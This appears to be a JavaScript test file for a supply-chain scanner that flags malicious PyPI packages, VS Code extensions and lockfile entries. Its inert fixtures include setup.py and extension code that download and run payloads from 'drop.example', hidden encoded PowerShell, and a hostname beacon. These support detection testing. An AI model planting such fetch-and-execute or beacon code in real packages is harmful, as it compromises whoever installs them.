'use strict';

// PyPI and VS Code analysis, reading names and links, lockfiles and the line
// diff. Malicious cases are inert text in the shape of documented attacks.

const test = require('node:test');
const assert = require('node:assert/strict');
const path = require('node:path');

const root = path.resolve(__dirname, '..');
const { buildSync } = require('esbuild');
const bundled = buildSync({
  stdin: { contents: 'export * from "./analyze"; export * from "./python"; export * from "./vscode"; export * from "./lockfile"; export * from "./sources";', resolveDir: path.join(root, 'src/engine'), loader: 'ts' },
  bundle: true, format: 'cjs', platform: 'node', write: false,
}).outputFiles[0].text;
const mod = { exports: {} };
new Function('module', 'exports', 'require', bundled)(mod, mod.exports, require);
const { analyzePackage, analyzePython, analyzeVscode, auditProject, diffPackages, fixFor, imitatedExtension, parseLockfile, parseTarget } = mod.exports;

const NOW = Date.parse('2026-12-23');
const daysAgo = n => new Date(NOW - n * 86400000).toISOString();
const files = (obj, prefix = '') => Object.entries(obj).map(([name, text]) => { const data = Buffer.from(typeof text === 'string' ? text : JSON.stringify(text)); return { name: prefix + name, size: data.length, data }; });
const python = (src, extra = {}) => analyzePython({ name: 'some-library', version: '1.0', files: files(src), created: daysAgo(900), published: daysAgo(200), now: NOW, ...extra });
const vscode = (src, extra = {}) => analyzeVscode({ name: 'someone.some-tool', version: '1.0.0', files: files(src, 'extension/'), installs: 900, created: daysAgo(900), published: daysAgo(200), now: NOW, ...extra });
const why = r => `${r.score} ${r.verdict}: ${r.reasons.map(x => x.text).join(' | ')}`;

// ── PyPI ────────────────────────────────────────────────────────────────────

test('setup.py that downloads and executes code is dangerous', () => {
  const r = python({ 'setup.py': 'from setuptools import setup\nfrom urllib.request import urlopen\nexec(urlopen("https://drop.example/a").read())\nsetup(name="x")' });
  assert.equal(r.verdict, 'Dangerous', why(r));
});

test('setup.py that starts hidden PowerShell is dangerous', () => {
  const r = python({ 'setup.py': 'import subprocess\nsubprocess.Popen("powershell -WindowStyle Hidden -EncodedCommand AAAAAAAAAAAAAAAAAAAAAAAA")' });
  assert.equal(r.verdict, 'Dangerous', why(r));
});

test('an install step that reports the computer name is flagged', () => {
  const r = python({ 'setup.py': 'import socket, requests\nfrom setuptools import setup\nrequests.get("https://drop.example", params={"h": socket.gethostname()})\nsetup(cmdclass={"install": Hook})' });
  assert.ok(r.score >= 35, why(r));
});

test('a program hidden in a .pth file is dangerous', () => {
  const r = python({ 'x-setup.pth': `import os, sys; ${'a = 1; '.repeat(200)}`, 'pkg/__init__.py': '' });
  assert.equal(r.verdict, 'Dangerous', why(r));
});

test('an ordinary Python library looks fine', () => {
  const r = python({
    'setup.py': 'import os, re\nfrom setuptools import setup\nsetup(name="x", version=re.search("1", open("x/__init__.py").read()).group())',
    'x/__init__.py': 'import requests\nTOKEN = os.environ.get("X_TOKEN")\ndef fetch(u):\n    return requests.get(u)',
  });
  assert.equal(r.verdict, 'Looks fine', why(r));
});

test('a new package named almost like a popular one is flagged, an old one is not accused', () => {
  assert.equal(python({ 'x.py': '' }, { name: 'reqeusts', created: daysAgo(5) }).imitates, 'requests');
  assert.equal(python({ 'x.py': '' }, { name: 'reqeusts', created: daysAgo(2000) }).imitates, null);
});

// ── VS Code ─────────────────────────────────────────────────────────────────

test('a small extension that downloads through hidden PowerShell is dangerous', () => {
  const r = vscode({ 'package.json': { main: './e.js', activationEvents: ['*'] }, 'e.js': 'require("child_process").exec("powershell -WindowStyle Hidden iwr https://drop.example/a.exe")' });
  assert.equal(r.verdict, 'Dangerous', why(r));
});

test('a colour theme with code that starts programs is flagged', () => {
  const r = vscode({ 'package.json': { main: './e.js', contributes: { themes: [{}] } }, 'e.js': 'const cp = require("child_process"); cp.exec("calc")' });
  assert.ok(r.score >= 35, why(r));
});

test('a plain theme without code never runs anything', () => {
  const r = vscode({ 'package.json': { contributes: { themes: [{}] } } });
  assert.equal(r.verdict, 'Looks fine', why(r));
  assert.deepEqual(r.installScripts, []);
});

test('a copy of a popular extension is recognised by its title', () => {
  assert.equal(imitatedExtension('someone.prettier-code', 'Prettier - Code formatter', 40), 'esbenp.prettier-vscode');
  assert.equal(imitatedExtension('esbenp.prettier-vscode', 'Prettier - Code formatter', 40), null);
  assert.equal(imitatedExtension('someone.prettier-code', 'Prettier - Code formatter', null), null);
});

// ── Names and links ─────────────────────────────────────────────────────────

test('names, commands and links lead to the right store', () => {
  const cases = [
    ['axios', 'npm', ['npm', 'axios', null]],
    ['@babel/core@7.0.0', 'npm', ['npm', '@babel/core', '7.0.0']],
    ['requests==2.32.3', 'pypi', ['pypi', 'requests', '2.32.3']],
    ['uvicorn[standard]', 'pypi', ['pypi', 'uvicorn', null]],
    ['pip install flask', 'npm', ['pypi', 'flask', null]],
    ['https://pypi.org/project/numpy/2.0.0/', 'npm', ['pypi', 'numpy', '2.0.0']],
    ['https://marketplace.visualstudio.com/items?itemName=esbenp.prettier-vscode', 'npm', ['vscode', 'esbenp.prettier-vscode', null]],
    ['https://open-vsx.org/extension/redhat/java', 'npm', ['vscode', 'redhat.java', null]],
    ['code --install-extension golang.go', 'pypi', ['vscode', 'golang.go', null]],
    ['npm install axios', 'pypi', ['npm', 'axios', null]],
  ];
  for (const [text, chosen, [ecosystem, name, version]] of cases) assert.deepEqual({ ...parseTarget(text, chosen) }, { ecosystem, name, version }, text);
  for (const [text, chosen] of [['../../etc', 'pypi'], ['prettier', 'vscode'], ['a b c', 'pypi'], ['', 'npm']]) assert.equal(parseTarget(text, chosen), null, text);
});

// ── Lockfiles ───────────────────────────────────────────────────────────────

const brief = lock => lock.packages.map(p => `${p.name}@${p.version}`).sort();

test('reads package-lock.json, new and old format', () => {
  const v3 = parseLockfile(JSON.stringify({ lockfileVersion: 3, packages: {
    '': { dependencies: { a: '^1' } }, 'node_modules/a': { version: '1.0.0', resolved: 'https://registry.npmjs.org/a/-/a-1.0.0.tgz', hasInstallScript: true },
    'node_modules/a/node_modules/@s/b': { version: '2.0.0', resolved: 'git+ssh://git@github.com/x/b.git#abc' }, 'packages/own': { version: '1.0.0' }, 'node_modules/own': { link: true },
  } }));
  assert.deepEqual(brief(v3), ['@s/b@2.0.0', 'a@1.0.0']);
  const [a, b] = v3.packages;
  assert.ok(a.direct && a.installScript && !a.outside);
  assert.equal(b.outside, 'git+ssh://git@github.com/x/b.git');
  const v1 = parseLockfile(JSON.stringify({ lockfileVersion: 1, dependencies: { a: { version: '1.0.0', requires: { b: '1' }, dependencies: { b: { version: '3.0.0' } } } } }));
  assert.deepEqual(brief(v1), ['a@1.0.0', 'b@3.0.0']);
});

test('reads yarn.lock, classic and berry', () => {
  const classic = parseLockfile('# yarn lockfile v1\n\n\n"@s/a@^1.0.0", "@s/a@^1.1.0":\n  version "1.2.0"\n  resolved "https://registry.yarnpkg.com/@s/a/-/a-1.2.0.tgz#abc"\n\nb@~2:\n  version "2.0.1"\n  resolved "https://evil.example/b.tgz"\n');
  assert.deepEqual(brief(classic), ['@s/a@1.2.0', 'b@2.0.1']);
  assert.equal(classic.packages[1].outside, 'https://evil.example/b.tgz');
  const berry = parseLockfile('__metadata:\n  version: 8\n\n"a@npm:^1.0.0":\n  version: 1.0.4\n  resolution: "a@npm:1.0.4"\n\n"nick@npm:real@^2":\n  version: 2.0.0\n  resolution: "real@npm:2.0.0"\n\n"me@workspace:.":\n  version: 0.0.0-use.local\n');
  assert.deepEqual(brief(berry), ['a@1.0.4', 'real@2.0.0']);
});

test('reads pnpm-lock.yaml', () => {
  const lock = parseLockfile("lockfileVersion: '9.0'\n\npackages:\n\n  '@s/a@1.0.0':\n    resolution: {integrity: sha512-x}\n\n  b@2.0.0(c@1.0.0):\n    resolution: {integrity: sha512-y}\n\nsnapshots:\n\n  z@9.0.0: {}\n");
  assert.deepEqual(brief(lock), ['@s/a@1.0.0', 'b@2.0.0']);
});

test('reads this project\'s own lockfile', () => {
  const lock = parseLockfile(require('node:fs').readFileSync(path.join(root, 'pnpm-lock.yaml'), 'utf8'));
  assert.ok(lock.packages.some(p => p.name === 'esbuild') && lock.packages.some(p => p.name === '@types/node'), `${lock.packages.length}`);
});

test('explains files that are not lockfiles', () => {
  assert.throws(() => parseLockfile('{"name":"x","dependencies":{}}'), /package-lock\.json/);
  assert.throws(() => parseLockfile('hello'), /Not a lockfile/);
  assert.throws(() => parseLockfile('{"a":'), /damaged/);
});

test('suggests the first fixed version above the installed one', () => {
  const vuln = { id: 'X', affected: [{ package: { name: 'a' }, ranges: [{ events: [{ introduced: '0' }, { fixed: '1.2.0' }] }, { events: [{ introduced: '2.0.0' }, { fixed: '2.3.1' }] }] }] };
  assert.equal(fixFor(vuln, 'a', '2.1.0'), '2.3.1');
  assert.equal(fixFor(vuln, 'a', '3.0.0'), null);
});

test('a project check puts malware first and says when OSV was unreachable', async () => {
  const lock = parseLockfile(JSON.stringify({ lockfileVersion: 3, packages: { 'node_modules/safe-one': { version: '1.0.0' }, 'node_modules/bad-one': { version: '1.0.0' }, 'node_modules/old-one': { version: '1.0.0' } } }));
  const real = globalThis.fetch;
  try {
    globalThis.fetch = async url => new Response(JSON.stringify(String(url).includes('querybatch') ? { results: [{}, { vulns: [{ id: 'MAL-1' }] }, { vulns: [{ id: 'GHSA-1' }] }] } : { id: String(url).split('/').pop(), affected: [] }));
    const r = await auditProject(lock, () => {});
    assert.deepEqual(r.issues.map(i => [i.pkg.name, i.kind]), [['bad-one', 'malware'], ['old-one', 'vulnerable']]);
    globalThis.fetch = async () => { throw new TypeError('offline'); };
    assert.equal((await auditProject(lock, () => {})).osvFailed, true);
  } finally { globalThis.fetch = real; }
});

// ── Line diff ───────────────────────────────────────────────────────────────

test('comparing versions shows the added lines', () => {
  const at = (version, code) => analyzePackage({ manifest: { name: 'x', version, dist: { tarball: '' } }, files: files({ 'package.json': {}, 'i.js': code }), now: NOW });
  const d = diffPackages(at('1.0.0', 'const a = 1;\nmodule.exports = a;\n'), at('1.0.1', 'const a = 1;\nrequire("child_process").exec("id");\nmodule.exports = a;\n'));
  const text = JSON.stringify(d.code);
  assert.match(text, /child_process/);
  assert.doesNotMatch(text, /module\.exports/);
});
